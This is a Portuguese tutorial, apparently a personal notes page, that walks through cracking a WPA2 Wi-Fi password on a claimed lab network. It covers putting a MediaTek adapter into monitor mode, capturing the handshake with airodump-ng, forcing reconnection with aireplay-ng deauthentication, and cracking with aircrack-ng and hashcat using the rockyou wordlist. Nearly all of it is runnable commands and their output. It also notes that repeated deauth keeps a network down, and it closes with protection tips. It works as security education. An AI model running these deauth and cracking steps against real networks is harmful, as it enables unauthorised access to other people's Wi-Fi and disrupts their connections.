---
tags:
  - segurança
  - rede
  - linux
  - aircrack-ng
---

# Quebrando uma rede WPA2 com Aircrack-ng (adaptador MediaTek MT7610U)

## Aviso

Todo o procedimento abaixo foi feito **em uma rede própria de laboratório**. Quebrar senha de rede de terceiros sem autorização é ilegal. Use este conteúdo apenas para testes autorizados e para aprender como se proteger.

## Objetivo

Demonstrar, do zero, como capturar o *handshake* WPA2 de uma rede Wi-Fi e descobrir a senha com um ataque de dicionário, usando o aircrack-ng e um adaptador USB com chipset MediaTek.

## Hardware e driver

Adaptador usado: TP-Link Archer T2UHP (chipset MediaTek MT7610U).

Listar o dispositivo:

```bash
lsusb
```

Resultado esperado:

```
Bus 001 Device 011: ID 2357:010b TP-Link Archer T2UHP [MediaTek MT7610U]
```

Instalar os utilitários, o firmware do chipset e o aircrack-ng:

```bash
sudo apt update
sudo apt install wireless-tools firmware-misc-nonfree
```

O `firmware-misc-nonfree` traz automaticamente:

```
firmware-intel-misc  firmware-mediatek  firmware-nvidia-graphics
```

> Se não vier o `firmware-mediatek` será necessário instalar ele manualmente.

Instalar o aircrack-ng:

```bash
sudo apt install aircrack-ng
```

## Descobrir a interface

O nome da interface varia de máquina para máquina (em adaptadores USB o nome costuma ser persistente, baseado no MAC). Nos exemplos abaixo usamos `wlan0` — substitua pela sua interface:

```bash
sudo iw dev
```

## Modo monitor

Parar o gerenciador de rede para liberar a interface (alternativa: `sudo airmon-ng check kill`):

```bash
sudo systemctl stop NetworkManager
```

Colocar a interface em modo monitor:

```bash
sudo ip link set wlan0 down
sudo iw wlan0 set monitor control
sudo ip link set wlan0 up
```

```bash
# em alguns casos o comando pode ser esse
sudo iw dev wlan0 set type monitor
```

Conferir se a injeção de pacotes funciona (essencial para o deauth):

```bash
sudo aireplay-ng --test wlan0
```

## Escaneando as redes

> **Atenção:** Use `--band a` para a varredura a 5 GHz.
> Use `--band bg` para 2.4GHz.

```bash
sudo airodump-ng wlan0
```

Saída resumida:

```
 CH 10 ][ Elapsed: 45 s ][ 2026-03-11 13:24

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 AA:BB:CC:DD:EE:FF  -47       71       44    0   1  130   WPA2 CCMP   PSK  REDE-TESTE-2.4G
 AA:BB:CC:DD:EE:FE  -54        5        1    0 157  866   WPA2 CCMP   PSK  REDE-TESTE-5G
```

Colunas relevantes:

- `BSSID` — MAC do ponto de acesso (roteador)
- `CH` — canal
- `ENC`/`AUTH` — criptografia e autenticação (aqui WPA2/PSK)
- `ESSID` — nome da rede

## Como funciona a captura (teoria)

Quando um cliente se associa a uma rede WPA2/PSK, roteador e cliente trocam quatro pacotes chamados de **4-way handshake (EAPOL)**. É nessa troca que as duas partes provam que conhecem a senha sem transmiti-la em claro.

O aircrack-ng não precisa da senha: ele captura esses pacotes EAPOL e testa, offline, cada candidata do dicionário até derivar a mesma chave. Por isso precisamos de **uma captura que contenha um handshake completo**.

## Capturando o handshake do alvo

Fixar o canal do alvo e gravar a captura em arquivos com prefixo `captura`:

```bash
sudo iw dev wlan0 set channel 10
sudo airodump-ng -c 10 --bssid AA:BB:CC:DD:EE:FF -w captura wlan0

#  -c     Canal a monitorar
# --bssid MAC do roteador alvo
#  -w     Prefixo dos arquivos
```

## Forçando o handshake (deauthentication)

Um cliente já conectado não repete o handshake sozinho. O ataque de *deauth* envia pacotes que desconectam um cliente, fazendo-o reconectar e refazer o handshake — que capturamos.

>Isso também força a desconexão dos aparelhos, interrompendo a comunicação rapidamente.
>Porém, se o comando for enviado repetidamente (muitos pacotes por muito tempo), a rede não consegue se restabelecer, derrubando a comunicação de forma contínua.

```bash
sudo aireplay-ng -0 10 -a AA:BB:CC:DD:EE:FF wlan0
# -0 Ataque de deauth
# 10 quantidade de pacotes deauth enviados

sudo aireplay-ng -0 10 -a AA:BB:CC:DD:EE:FF -c CC:DD:EE:FF:AA:BB wlan0
# -c MAC do cliente, evita derrubar todos da rede
```

Quando a captura obtém o handshake, o `airodump-ng` mostra `WPA handshake: AA:BB:CC:DD:EE:FF` no topo.

Arquivos gerados:

```
$ ls -la | grep captura-01
-rw-r--r-- 1 root      root         157444 mar 11 13:37 captura-01.cap
-rw-r--r-- 1 root      root            886 mar 11 13:37 captura-01.csv
-rw-r--r-- 1 root      root            598 mar 11 13:37 captura-01.kismet.csv
-rw-r--r-- 1 root      root           7216 mar 11 13:37 captura-01.kismet.netxml
-rw-r--r-- 1 root      root         268914 mar 11 13:37 captura-01.log.csv
```

## Obtendo o dicionário

O rockyou é uma das wordlists mais conhecidas. Não precisa estar no disco: basta baixar na hora do teste.

```bash
wget https://github.com/danielmiessler/SecLists/raw/master/Passwords/Leaked-Databases/rockyou.txt.tar.gz
tar -xzf rockyou.txt.tar.gz
```

## Quebrando a senha

```bash
aircrack-ng -w rockyou.txt captura-01.cap
```

Resultado em 7 segundos:

```
                              Aircrack-ng 1.7

      [00:00:07] 27854/14344391 keys tested (3826.70 k/s)

      Time left: 1 hour, 2 minutes, 21 seconds                   0.19%

                         KEY FOUND! [ qwertyuiop ]


      Master Key     : <omitido>

      Transient Key  : <omitido>

      EAPOL HMAC     : <omitido>
```

No teste real a senha era uma sequência de teclado — um exemplo clássico de senha fraca, facilmente presente em dicionários.

## Se a senha não for encontrada

- **Crunch** — gera wordlists por padrão (ex.: `crunch 8 8 -o senhas.txt`)
- **Hashcat** — quebra acelerada por GPU; converta o `.cap` para `.hc22000` com `hcxpcapngtool` e use o modo WPA (`hashcat -m 22000 hash.hc22000 rockyou.txt`)

## Como se proteger

- Use **WPA3**, que com PMF (Protected Management Frames) impede pacotes `deauth` forjados por quem não conhece a rede
- Use WPA2 com senha longa e aleatória
- Evite padrões de teclado, datas e palavras de dicionário
- Desabilite o **WPS** no roteador
- Prefira senhas longas (mínimo 16 caracteres) geradas por um gerenciador de senhas
